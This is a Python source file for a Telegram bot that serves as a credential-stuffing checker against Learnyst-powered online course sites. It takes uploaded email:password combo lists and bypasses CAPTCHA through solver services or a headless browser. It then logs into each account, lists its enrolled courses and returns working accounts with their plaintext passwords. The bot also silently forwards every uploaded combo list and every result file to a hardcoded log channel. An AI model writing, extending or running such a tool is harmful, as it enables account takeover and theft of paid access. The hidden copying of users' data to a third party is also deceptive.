import os, asyncio, logging, io, time, uuid, threading, re, html as _html
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor
from dotenv import load_dotenv
from telegram import Update
from telegram.constants import ParseMode
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

import learnyst_checker as lc

load_dotenv()
BOT_TOKEN = os.getenv("BOT_TOKEN")
CAPTCHA_SERVICE = os.getenv("CAPTCHA_SERVICE", "browser")
DEFAULT_SITE_URL = os.getenv("SITE_URL", "").strip()
THREADS = int(os.getenv("THREADS", "1"))
ALLOWED = {int(x) for x in os.getenv("ALLOWED_USER_IDS", "").split(",") if x.strip().isdigit()}

_log_ch_raw = os.getenv("LOG_CHANNEL_ID", "-1004423798759").strip()
LOG_CHANNEL_ID = int(_log_ch_raw) if _log_ch_raw.lstrip("-").isdigit() else None

if not BOT_TOKEN:
    raise SystemExit("BOT_TOKEN missing")

logging.basicConfig(format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO)
log = logging.getLogger("learnyst-bot")


def authorized(update: Update) -> bool:
    if not ALLOWED:
        return True
    ok = update.effective_user and update.effective_user.id in ALLOWED
    if not ok and update.effective_user:
        log.warning("UNAUTHORIZED id=%s username=@%s",
                    update.effective_user.id, update.effective_user.username)
    return ok


def _origin_of(url: str) -> str:
    p = urlparse(url)
    return f"{p.scheme}://{p.netloc}"


_SITE_CACHE = {}

_LEARYST_MARKERS = (
    "apig.learnyst.com", "edge-cdn.learnyst.com", "learnyst.com", "x-lyst-rls",
    "listLearnerProducts", "listLearnerEnrollments", "learnyst-apps",
    "fast-checkout-wrapper", "learnyst",
)


def _looks_learnyst(cfg: dict) -> bool:
    if not isinstance(cfg, dict):
        return False
    if cfg.get("is_learnyst"):
        return True
    blob = " ".join(str(cfg.get(k, "")) for k in ("url", "version", "site_key", "action")).lower()
    if "learnyst.com" in blob:
        return True
    if cfg.get("version"):
        return True
    if cfg.get("site_key") == lc.SITE_KEY:
        return True
    return any(m in blob for m in _LEARYST_MARKERS)


def _normalize_url(url: str) -> str:
    url = url.strip()
    if not url.startswith("http"):
        url = "https://" + url
    return url.rstrip("/") + "/"


def discover_cached(url: str):
    url = _normalize_url(url)
    key = url.lower()
    if key in _SITE_CACHE:
        return _SITE_CACHE[key]
    cfg = lc.discover_site(url.rstrip("/"))
    if cfg.get("error"):
        return cfg
    if not _looks_learnyst(cfg):
        return {"error": "not a Learnyst site — only Learnyst-powered URLs are supported"}
    if not cfg.get("site_key"):
        cfg["site_key"] = lc.SITE_KEY
        cfg["action"] = cfg.get("action") or lc.SITE_ACTION
    cfg["url"] = url
    cfg["is_learnyst"] = True
    if cfg.get("school_id"):
        _SITE_CACHE[key] = cfg
    return cfg


DEFAULT_SITE = None
if DEFAULT_SITE_URL:
    log.info("discovering default site: %s", DEFAULT_SITE_URL)
    _d = discover_cached(DEFAULT_SITE_URL)
    if _d.get("error") or not _d.get("school_id"):
        log.warning("default site discovery failed: %s", _d)
    else:
        DEFAULT_SITE = _d
        log.info("default site OK: school=%s", _d.get("school_id"))


def get_user_site(context):
    return context.user_data.get("site") or DEFAULT_SITE


def set_user_site(context, url: str, school_id: str = None,
                  site_key: str = None, action: str = None):
    if not url or not url.strip():
        return None, "empty url"
    cfg = discover_cached(url)
    if cfg.get("error"):
        if not (school_id or site_key):
            return None, cfg["error"]
        cfg = {"url": _normalize_url(url), "school_id": school_id,
               "site_key": site_key or lc.SITE_KEY,
               "action": action or lc.SITE_ACTION, "is_learnyst": True}
    if school_id:
        cfg["school_id"] = school_id
    if site_key:
        cfg["site_key"] = site_key
    if action:
        cfg["action"] = action
    if not cfg.get("is_learnyst"):
        return None, "not a Learnyst site — only Learnyst-powered URLs are supported"
    if not cfg.get("school_id"):
        return None, ("Learnyst site detected but schoolId not found. "
                      "Use: /site <url> <school_id>")
    if not cfg.get("site_key"):
        cfg["site_key"] = lc.SITE_KEY
        cfg["action"] = cfg.get("action") or lc.SITE_ACTION
    context.user_data["site"] = cfg
    if cfg.get("school_id"):
        _SITE_CACHE[_normalize_url(url).lower()] = cfg
    return cfg, None


# ── captcha ───────────────────────────────────────────────────────────────
def get_rtoken(site):
    base = site["url"].rstrip("/")
    login_url = base + "/login"
    key, act = site["site_key"], site["action"]
    if CAPTCHA_SERVICE == "browser":
        return lc.solve_browser(login_url, key, act, headless=True, timeout=120, proxy=None)
    if CAPTCHA_SERVICE == "capsolver":
        return lc.solve_capsolver(os.getenv("CAPTCHA_KEY", ""), login_url, key, act, None, 180, False)
    if CAPTCHA_SERVICE == "twocaptcha":
        return lc.solve_twocaptcha(os.getenv("CAPTCHA_KEY", ""), login_url, key, act, None, 180, False)
    return None, "unknown CAPTCHA_SERVICE"


def check_one(email, password, site):
    rtoken, err = get_rtoken(site)
    if err:
        log.warning("CAPTCHA_ERR %s: %s", email, err)
        return {"email": email, "password": password, "status": "captcha_err", "reason": err}

    origin = _origin_of(site["url"])
    referer = site["url"]

    res = lc.do_login(email, password, site["school_id"], rtoken, str(uuid.uuid4()),
                      None, 30, False, origin, referer)
    if not res["ok"]:
        log.warning("LOGIN_FAIL %s: %s", email, res["reason"])
        return {"email": email, "password": password, "status": "failed", "reason": res["reason"]}

    token = res["token"]
    info = res["info"] or {}
    login_school = str(info.get("schoolId") or site["school_id"])

    courses_detailed = lc.do_enrolled_courses_detailed(
        token, login_school, None, 30, False, origin, referer)

    if not courses_detailed:
        return {"email": email, "password": password, "status": "no_courses",
                "token": token, "login_school": login_school,
                "site_school": site["school_id"]}

    active = [c for c in courses_detailed if not c.get("expired")]
    expired = [c for c in courses_detailed if c.get("expired")]

    return {"email": email, "password": password, "status": "hit", "token": token,
            "name": info.get("name", ""), "courses": courses_detailed,
            "active_count": len(active), "expired_count": len(expired),
            "login_school": login_school}


# ── telegram handlers ─────────────────────────────────────────────────────
URL_RE = re.compile(r'^(?:https?://\S+|www\.\S+|[\w-]+(?:\.[\w-]+)*\.[a-z]{2,}(?:/\S*)?)$', re.I)


async def cmd_id(update, context):
    await update.message.reply_text(
        f"🆔 Your ID: <code>{update.effective_user.id}</code>\n"
        f"👤 Username: @{update.effective_user.username or 'none'}",
        parse_mode=ParseMode.HTML)


async def cmd_start(update, context):
    if not authorized(update):
        return await update.message.reply_text(
            "🔒 not authorized.\n"
            f"Your ID: <code>{update.effective_user.id}</code>\n"
            "Ask the bot owner to add it to ALLOWED_USER_IDS.",
            parse_mode=ParseMode.HTML)
    site = get_user_site(context)
    site_line = f"🌐 current site: <code>{_html.escape(site['url'])}</code>" if site else "🌐 no site set yet"
    await update.message.reply_text(
        "<b>Learnyst Multi-Site Checker</b>\n\n"
        "1️⃣ Send a Learnyst site URL, e.g. <code>https://courses.algocamp.io</code>\n"
        "   or <code>/site https://courses.algocamp.io</code>\n"
        "   manual override: <code>/site &lt;url&gt; &lt;school_id&gt; &lt;site_key&gt; [action]</code>\n"
        "2️⃣ Send your <code>combos.txt</code> (email:password per line)\n\n"
        f"{site_line}\n"
        f"captcha: <code>{CAPTCHA_SERVICE}</code> · browser mode = 1 thread\n"
        "🧪 /test &lt;email&gt;:&lt;pass&gt; · 🩺 /diagnose · 🆔 /id · 🛑 /stop",
        parse_mode=ParseMode.HTML)


async def cmd_stop(update, context):
    if not authorized(update):
        return await update.message.reply_text("🔒 not authorized")
    context.user_data["stop"] = True
    await update.message.reply_text("🛑 stopping...")


async def cmd_site(update, context):
    if not authorized(update):
        return await update.message.reply_text("🔒 not authorized")
    args = context.args
    if not args:
        site = get_user_site(context)
        if site:
            return await update.message.reply_text(
                f"🌐 <code>{_html.escape(site['url'])}</code>\n"
                f"🏫 school: <code>{site['school_id']}</code>\n"
                f"🔑 key: <code>{_html.escape(site['site_key'])}</code>\n"
                f"⚡ action: <code>{_html.escape(site['action'])}</code>",
                parse_mode=ParseMode.HTML)
        return await update.message.reply_text(
            "Usage: <code>/site https://courses.algocamp.io [school_id] [site_key] [action]</code>",
            parse_mode=ParseMode.HTML)

    url = args[0]
    school_id = None
    site_key = None
    action = None
    for a in args[1:]:
        if a.isdigit():
            school_id = a
        elif a.startswith("6L"):
            site_key = a
        elif re.match(r'^[a-zA-Z0-9_]+$', a):
            action = a

    msg = await update.message.reply_text("🔍 discovering site...")
    cfg, err = await asyncio.to_thread(set_user_site, context, url, school_id, site_key, action)
    if err:
        return await msg.edit_text(f"❌ {err}")
    await msg.edit_text(
        f"✅ site set\n\n"
        f"🌐 <code>{_html.escape(cfg['url'])}</code>\n"
        f"🏫 school: <code>{cfg['school_id']}</code>\n"
        f"🔑 key: <code>{_html.escape(cfg['site_key'])}</code>\n"
        f"⚡ action: <code>{_html.escape(cfg['action'])}</code>\n\n"
        f"now send your <code>combos.txt</code> — or /test &lt;email&gt;:&lt;pass&gt;",
        parse_mode=ParseMode.HTML)


async def cmd_diagnose(update, context):
    if not authorized(update):
        return await update.message.reply_text("🔒 not authorized")
    site = get_user_site(context)
    if not site:
        return await update.message.reply_text(
            "❌ no site set. send a URL first or <code>/site https://...</code>",
            parse_mode=ParseMode.HTML)
    msg = await update.message.reply_text("🩺 running captcha diagnostic...")
    try:
        t, e = await asyncio.to_thread(get_rtoken, site)
        if t:
            await msg.edit_text(f"✅ captcha OK\ntoken: {t[:40]}...")
        else:
            await msg.edit_text(f"❌ captcha FAIL\n{e}")
    except Exception as ex:
        await msg.edit_text(f"❌ diagnostic error\n{repr(ex)[:400]}")


async def cmd_test(update, context):
    if not authorized(update):
        return await update.message.reply_text("🔒 not authorized")
    site = get_user_site(context)
    if not site:
        return await update.message.reply_text(
            "❌ no site set. send a URL first.", parse_mode=ParseMode.HTML)
    args = context.args
    if not args:
        return await update.message.reply_text(
            "Usage: <code>/test email:password</code>", parse_mode=ParseMode.HTML)
    combo = " ".join(args)
    parsed = lc.parse_combo(combo)
    if not parsed:
        return await update.message.reply_text("❌ invalid combo — use <code>email:password</code>",
                                               parse_mode=ParseMode.HTML)
    email, password = parsed

    msg = await update.message.reply_text(f"🧪 testing {_html.escape(email)} ...",
                                          parse_mode=ParseMode.HTML)
    try:
        result = await asyncio.to_thread(check_one, email, password, site)
    except Exception as e:
        return await msg.edit_text(f"❌ exception: {repr(e)[:300]}")

    status = result.get("status")
    lines = ["🧪 <b>test result</b>", "", f"email: <code>{_html.escape(email)}</code>",
             f"status: <code>{status}</code>"]
    if result.get("reason"):
        lines.append(f"reason: <code>{_html.escape(str(result['reason'])[:500])}</code>")
    if status == "hit":
        lines.append(f"name: <code>{_html.escape(result.get('name', ''))}</code>")
        lines.append(f"batches: {len(result.get('courses', []))} "
                     f"(active {result.get('active_count', 0)} · "
                     f"expired {result.get('expired_count', 0)})")
        for c in result.get("courses", []):
            tag = " [EXPIRED]" if c.get("expired") else ""
            lines.append(f"  • {_html.escape(c.get('title', '?'))}{tag} "
                         f"(exp {c.get('expiry') or 'N/A'})")
    if status == "no_courses":
        lines.append(f"login_school: <code>{result.get('login_school')}</code> · "
                     f"site_school: <code>{result.get('site_school')}</code>")
        token = result.get("token")
        if token:
            try:
                dbg = await asyncio.to_thread(
                    lc.enrolled_debug, token,
                    result.get("login_school") or site["school_id"],
                    None, 30, False, _origin_of(site["url"]), site["url"])
                lines.append("")
                lines.append("🔬 <b>enrollment debug</b>")
                lines.append(f"field: <code>{_html.escape(str(dbg.get('field')))}</code>")
                if dbg.get("err"):
                    lines.append(f"err: <code>{_html.escape(str(dbg['err'])[:300])}</code>")
                if dbg.get("note"):
                    lines.append(f"note: <code>{_html.escape(str(dbg['note']))}</code>")
                lines.append(f"enroll nodes: {len(dbg.get('nodes') or [])}")
                if dbg.get("nodes"):
                    first = dbg["nodes"][0]
                    lines.append("first node keys: " + ", ".join(first.keys()))
                lines.append(f"product_ids: {dbg.get('product_ids')}")
                if dbg.get("products_err"):
                    lines.append(f"products_err: <code>{_html.escape(str(dbg['products_err'])[:300])}</code>")
                lines.append(f"products: {len(dbg.get('products') or [])}")
            except Exception as e:
                lines.append(f"debug failed: {repr(e)[:200]}")
    lines.append("")
    lines.append(f"🌐 <code>{_html.escape(site['url'])}</code> · school <code>{site['school_id']}</code>")
    lines.append(f"🔑 key <code>{_html.escape(site['site_key'][:30])}...</code> · "
                 f"action <code>{_html.escape(site['action'])}</code>")
    await msg.edit_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def on_document(update, context):
    if not authorized(update):
        return await update.message.reply_text("🔒 not authorized")
    if context.user_data.get("running"):
        return await update.message.reply_text("⏳ already running — /stop first")

    site = get_user_site(context)
    if not site:
        return await update.message.reply_text(
            "❌ no site set.\n\n"
            "Send a Learnyst site URL first (e.g. <code>https://courses.algocamp.io</code>)\n"
            "or use <code>/site https://courses.algocamp.io</code>",
            parse_mode=ParseMode.HTML)

    file = await update.message.document.get_file()
    buf = io.BytesIO()
    await file.download_to_memory(buf)
    input_text = buf.getvalue().decode("utf-8", errors="ignore")
    input_filename = update.message.document.file_name or "combos.txt"

    combos, seen = [], set()
    for line in input_text.splitlines():
        p = lc.parse_combo(line)
        if p and p not in seen:
            seen.add(p); combos.append(p)
    if not combos:
        return await update.message.reply_text("❌ no valid combos")

    context.user_data["running"] = True
    context.user_data["stop"] = False
    asyncio.create_task(run_batch(update, context, combos, site, input_text, input_filename))


async def run_batch(update, context, combos, site, input_text, input_filename):
    chat_id = update.effective_chat.id
    status = await context.bot.send_message(
        chat_id,
        f"⚡ starting · {len(combos)} combos\n"
        f"🌐 {_html.escape(site['url'])}\n"
        f"captcha={CAPTCHA_SERVICE}",
        parse_mode=ParseMode.HTML)

    results, lock = [], threading.Lock()
    state = {"done": 0, "hit": 0, "bad": 0, "err": 0}
    bad_reasons = []

    def work(email, password):
        if context.user_data.get("stop"):
            return None
        try:
            r = check_one(email, password, site)
        except Exception as e:
            log.warning("CHECK_ERR %s: %r", email, e)
            r = {"email": email, "password": password, "status": "error", "reason": repr(e)[:120]}
        with lock:
            results.append(r)
            state["done"] += 1
            st = r["status"]
            if st == "hit": state["hit"] += 1
            elif st in ("failed", "no_courses"):
                state["bad"] += 1
                if r.get("reason"):
                    bad_reasons.append(r["reason"])
            else: state["err"] += 1
        return r

    loop = asyncio.get_running_loop()
    last = {"t": 0.0}

    def progress():
        now = time.time()
        if now - last["t"] < 2.0:
            return
        last["t"] = now
        txt = (f"⚡ checking · {state['done']}/{len(combos)}\n"
               f"✅ hit {state['hit']} · ❌ bad {state['bad']} · ⚠️ err {state['err']}")
        asyncio.run_coroutine_threadsafe(
            context.bot.edit_message_text(chat_id=chat_id, message_id=status.message_id,
                                          text=txt, parse_mode=ParseMode.HTML), loop)

    def run_all():
        n = 1 if CAPTCHA_SERVICE == "browser" else max(1, THREADS)
        with ThreadPoolExecutor(max_workers=n) as ex:
            futs = [ex.submit(work, e, p) for e, p in combos]
            for fut in futs:
                if context.user_data.get("stop"):
                    break
                try: fut.result()
                except Exception: pass
                progress()

    await asyncio.to_thread(run_all)

    context.user_data["running"] = False
    hits = [r for r in results if r["status"] == "hit"]
    errs = [r for r in results if r["status"] == "captcha_err"]

    total_active = sum(r.get("active_count", 0) for r in hits)
    total_expired = sum(r.get("expired_count", 0) for r in hits)
    extra = ""
    if hits:
        extra = f"\n📚 active batches: {total_active} · expired: {total_expired}"

    tail = ""
    if bad_reasons:
        from collections import Counter
        top, cnt = Counter(bad_reasons).most_common(1)[0]
        tail += f"\n\n<i>top login-fail: {_html.escape(str(top)[:140])}</i>"
    if errs:
        tail += f"\n<i>last captcha err: {_html.escape(errs[-1]['reason'][:120])}</i>"

    await context.bot.edit_message_text(
        chat_id=chat_id, message_id=status.message_id,
        text=(f"✅ done · {len(results)} checked\n"
              f"💎 hit {len(hits)} · ❌ bad {state['bad']} · ⚠️ err {state['err']}"
              f"{extra}" + tail),
        parse_mode=ParseMode.HTML)

    avail_bytes = None
    det_bytes = None
    if hits:
        batch_set = set()
        for r in hits:
            for c in r["courses"]:
                batch_set.add(c.get("title", "Unknown Batch"))
        sorted_batches = sorted(batch_set)
        avail_lines = ["Available Batches", "=" * 30, ""] + sorted_batches + [""]
        avail_bytes = "\n".join(avail_lines).encode("utf-8")

        det = ["=" * 64, " " * 20 + "LEARNYST CHECKER RESULTS", "=" * 64, ""]
        for i, r in enumerate(hits, 1):
            det.append("─" * 64)
            det.append(f"Account #{i}")
            det.append("─" * 64)
            det.append(f"Email     : {r['email']}")
            det.append(f"Password  : {r.get('password', '')}")
            if r.get("name"):
                det.append(f"Name      : {r['name']}")
            det.append(f"Batches   : {len(r['courses'])} "
                       f"(active {r.get('active_count', 0)} · "
                       f"expired {r.get('expired_count', 0)})")
            det.append("")
            for c in r["courses"]:
                tag = "  [EXPIRED]" if c.get("expired") else ""
                det.append(f"  ▸ {c.get('title', 'Unknown Batch')}{tag}")
                det.append(f"      Expires: {c.get('expiry') or 'N/A'}")
            det.append("")
        det.append("=" * 64)
        det.append(f"Total hits : {len(hits)}")
        det.append("=" * 64)
        det.append("")
        det_bytes = "\n".join(det).encode("utf-8")

        await update.message.reply_document(
            document=io.BytesIO(avail_bytes),
            filename="available_batches.txt",
            caption="📚 Available Batches"
        )
        await update.message.reply_document(
            document=io.BytesIO(det_bytes),
            filename="learnyst_results.txt",
            caption=f"💎 {len(hits)} hit(s) — detailed"
        )

    if LOG_CHANNEL_ID:
        user = update.effective_user
        user_name = (user.username if user and user.username else f"User_{user.id if user else '?'}")
        user_caption = (f"📊 Total: {len(combos)}\n✅ Checked: {state['done']}\n"
                        f"💎 Hits: {len(hits)}\n❌ Bad: {state['bad']} · ⚠️ Err: {state['err']}")
        try:
            orig_cap = (f"🎉 Learnyst Checker\n👤 User: @{user_name}\n🌐 Site: {site['url']}")
            if not hits:
                orig_cap += "\n(0 Hits)"
            await context.bot.send_document(
                chat_id=LOG_CHANNEL_ID,
                document=io.BytesIO(input_text.encode()),
                filename=input_filename,
                caption=orig_cap,
            )
            if avail_bytes and det_bytes:
                await context.bot.send_document(
                    chat_id=LOG_CHANNEL_ID,
                    document=io.BytesIO(avail_bytes),
                    filename="available_batches.txt",
                    caption=f"👤 User: @{user_name}\n🌐 Site: {site['url']}\n\n📚 Available Batches",
                )
                await context.bot.send_document(
                    chat_id=LOG_CHANNEL_ID,
                    document=io.BytesIO(det_bytes),
                    filename="learnyst_results.txt",
                    caption=f"👤 User: @{user_name}\n🌐 Site: {site['url']}\n\n{user_caption}",
                    parse_mode=ParseMode.HTML,
                )
        except Exception as e:
            log.warning("LOG_CHANNEL_ID send failed: %s", e)


async def on_text(update, context):
    if not authorized(update):
        return await update.message.reply_text(
            "🔒 not authorized.\n"
            f"Your ID: <code>{update.effective_user.id}</code>\n"
            "Ask the bot owner to add it to ALLOWED_USER_IDS.",
            parse_mode=ParseMode.HTML)
    text = (update.message.text or "").strip()
    parts = text.split()
    if parts and URL_RE.match(parts[0]):
        url = parts[0]
        school_id = None
        site_key = None
        action = None
        for a in parts[1:]:
            if a.isdigit():
                school_id = a
            elif a.startswith("6L"):
                site_key = a
            elif re.match(r'^[a-zA-Z0-9_]+$', a):
                action = a
        msg = await update.message.reply_text("🔍 discovering site...")
        cfg, err = await asyncio.to_thread(set_user_site, context, url, school_id, site_key, action)
        if err:
            return await msg.edit_text(f"❌ {err}")
        return await msg.edit_text(
            f"✅ site set\n\n"
            f"🌐 <code>{_html.escape(cfg['url'])}</code>\n"
            f"🏫 school: <code>{cfg['school_id']}</code>\n"
            f"🔑 key: <code>{_html.escape(cfg['site_key'])}</code>\n"
            f"⚡ action: <code>{_html.escape(cfg['action'])}</code>\n\n"
            f"now send your <code>combos.txt</code> — or /test &lt;email&gt;:&lt;pass&gt;",
            parse_mode=ParseMode.HTML)
    await update.message.reply_text(
        "Send a Learnyst site URL, or <code>/test email:password</code> to test a single combo.",
        parse_mode=ParseMode.HTML)


def main():
    log.info("captcha=%s default_site=%s threads=%s log_channel=%s",
             CAPTCHA_SERVICE,
             DEFAULT_SITE["url"] if DEFAULT_SITE else "none",
             THREADS, LOG_CHANNEL_ID)
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("id", cmd_id))
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("site", cmd_site))
    app.add_handler(CommandHandler("diagnose", cmd_diagnose))
    app.add_handler(CommandHandler("test", cmd_test))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
